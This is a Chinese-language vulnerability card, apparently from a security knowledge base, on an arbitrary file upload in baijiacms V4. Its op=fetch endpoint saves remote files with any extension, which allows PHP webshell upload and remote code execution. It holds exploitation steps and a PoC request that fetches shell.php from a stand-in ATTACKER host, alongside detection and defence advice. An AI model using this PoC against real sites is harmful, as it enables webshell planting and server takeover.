---
id: web-generic-file-upload-baijiacms-fetch-net-file-upload-arbitrary-extension
title: baijiacms fetch_net_file_upload 远程下载任意后缀文件落 Web 目录：附件接口 op=fetch 绕过 file_upload 的扩展名白名单直接传 PHP
type: scenario
domain: web
path: web/generic/file-upload
technique: baijiacms-fetch-net-file-upload-arbitrary-extension
aliases:
- baijiacms 任意文件上传
- fetch_net_file_upload
- op=fetch
- baijiacms V4 RCE
- CNVD-2023-00008
- 远程下载上传
tags:
- php
- baijiacms
- file-upload
- webshell
- cms
- remote-fetch
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: baijiacms V4（原文所用代码库）
verification:
  verified_by: verifier-V762
  verified_at: '2026-11-14T15:51:04+08:00'
  notes: 已对照原文与全部28图核对：file.php:20 op=fetch→fetch_net_file_upload、common.inc.php:617 pathinfo取扩展名无白名单、file_put_contents落attachment/、img19响应(HTTP 500但body含attachment/url)与img20访问phpinfo均一致；修正：失败分支代码原文为$result['message']='提取失败.';return $result;（原卡写成return error(...)）、PoC状态200→500、『无需登录』改为public模块+站点PHPSESSID（登录态未说明）。affected_versions保留baijiacms V4（原文所用代码库），未扩大为厂商区间。未复跑环境。
---

## 一句话结论

baijiacms V4 的附件接口 `index.php?mod=site&act=public&do=file&op=fetch&url=...` 会把 `url` 交给 `fetch_net_file_upload()` 用 `file_get_contents` 下载并落盘到 `attachment/` 目录，保存时的扩展名直接取自 `pathinfo($url, PATHINFO_EXTENSION)` 且**没有任何白名单**（同文件里的 `file_upload()` 有 gif/jpg/png 白名单而此函数没有）；攻击者在自己的 HTTP 服务上放一个名为 `shell.php` 的文件并让 `url` 指向它，就能在 Web 根下写入可执行的 PHP webshell，访问即 RCE。

## 原理

- **入口与调用链**：`mod=site&act=public&do=file&op=fetch` 进入 `system/public/class/web/file.php`，第 20 行 `$file = fetch_net_file_upload($url)`（`$url = trim($_GP['url'])`），随后走 `includes/baijiacms/common.inc.php` 的 `fetch_net_file_upload()`。
- **扩展名完全由 URL 决定**：`$extention = pathinfo($url, PATHINFO_EXTENSION)`；`$path = '/attachment/'`；`$extpath = "{$extention}/" . date('Y/m/')`；`$filename = random(15) . ".{$extention}"`；最终 `$file_full_path = WEB_ROOT . $path . $extpath . $filename`。URL 以 `.php` 结尾，落地文件就以 `.php` 结尾。
- **写入用什么函数**：`if (file_put_contents($file_tmp_name, file_get_contents($url)) == false) { $result['message'] = '提取失败.'; return $result; }`——`file_get_contents` 把远程内容读入内存，`file_put_contents` 写到 `attachment/<ext>/<Y>/<m>/<随机>.<ext>`。远程取不到内容（4xx/超时）时返回失败，不会走到 `file_save`。
- **为什么能形成 RCE**：`attachment/` 位于 Web 根内，Apache/MAMP 默认按扩展名交给 PHP 解析；文章在同一环境上传 `whoami.php` 后直接访问 `/baijiacms/attachment/php/2023/02/<随机>.php`，返回 phpinfo，证明 `.php` 被解析执行。
- **与 `file_upload()` 的对比（根因）**：`file_upload()` 对扩展名做白名单（gif/jpg/jpeg/png 等），且用随机文件名；`fetch_net_file_upload()` 是复制粘贴出的「远程版本」，只保留了随机文件名和日期目录，**漏掉了扩展名白名单**，是典型的校验逻辑未同步到另一条代码路径。
- **附带 SSRF 面**：`file_get_contents($url)` 由服务端发起任意 HTTP 请求，可用来探测内网/本机端口（本例即请求本机 `127.0.0.1:9999`），但它只是上传链的前置步骤，本条最终危害是文件写入。

## 触发条件

- 目标为 baijiacms V4，`attachment/` 目录可写且位于 Web 根下，Web 服务器按扩展名解析 PHP。
- 服务端允许出站 HTTP（至少能访问到攻击者控制或可上传内容的 URL），且 `allow_url_fopen` 开启（`file_get_contents` 取 http）。
- 附件接口位于 public 模块，原文直接带站点 `PHPSESSID` 请求即可调用（`mod=site&act=public&do=file`）；是否需要登录态原文未说明，未验证。

## 利用步骤

1. 在自己的 HTTP 服务上放置 webshell，例如 `shell.php`（内容为 `<?php phpinfo();?>` 或一句话）。
2. 请求 fetch 接口：`/baijiacms/index.php?mod=site&act=public&do=file&op=fetch&url=http://attacker:9999/shell.php&status=1&beid=1`。
3. 观察响应 JSON 中的 `attachment`/`url` 字段，得到落地路径与随机文件名（如 `attachment/php/2023/02/x2G0uNaX2OdZXuu.php`）。
4. 访问该路径，PHP 被执行（文章回显 phpinfo）；替换为命令执行 webshell 即可控制服务器。

## PoC

```http
GET /baijiacms/index.php?mod=site&act=public&do=file&op=fetch&url=http://ATTACKER:9999/shell.php&status=1&beid=1 HTTP/1.1
Host: target

HTTP/1.0 500 Internal Server Error
{"name":null,"ext":"php","filename":"php","attachment":"php/2023/02/x2G0uNaX2OdZXuu.php","url":"http://target/baijiacms/attachment\/php/2023/02/x2G0uNaX2OdZXuu.php","is_image":1}
```

注：文章截图（img19）中该请求虽返回 500（后续 `system('convert ...')` 等处理报错），响应体仍返回 `attachment`/`url` 字段，文件已经落盘；随后正常访问该路径即执行 PHP。

```text
访问 http://target/baijiacms/attachment/php/2023/02/x2G0uNaX2OdZXuu.php
→ PHP Version 5.6.40（phpinfo 执行，webshell 成立）
```

## 变体与关联

- **其它可解析扩展**：`.phtml`、`.php5`、`.pht`，或配合 `.htaccess`/解析漏洞；扩展名取自 URL，任意后缀均可写入（包括无后缀文件）。
- **同根因的命令注入**：同一 `file_save()` 还会把 `file_full_path` 拼进 `system('convert ...')`，扩展名里的 `;`/`|` 可注入命令，见 [[web-php-rce-baijiacms-filesave-extension-command-injection]]。
- **其他 CMS 的同类问题**：上传与远程抓取两条代码路径校验不一致很常见，审计时对所有「保存文件」的调用点逐一核对扩展名/内容校验。
- **关联**：[[web-generic-file-upload-dotnet-uploadpicture-aspx-webshell]]（无后缀校验上传）、[[web-php-rce-chamilo-bigupload-post-unsupported-php-upload-rce]]（同属 CMS 上传 RCE）。

## 检测与防御

- 检测：`op=fetch` 带外链 URL 的请求、响应 JSON 中出现 `attachment` 与随机文件名；`attachment/` 目录下出现 `.php`/`.phtml` 等可执行文件；服务端对同一外部 URL 的集中请求（上传失败重试）。
- 防御：远程下载保存时复用统一的扩展名白名单/内容类型校验，重命名为不可执行后缀（如 `.txt`/随机无后缀）并放到 Web 不可执行目录；`attachment/` 关闭 PHP 解析；限制 `file_get_contents` 的 URL 白名单（禁止任意出站与内网地址）；升级到修复版本。
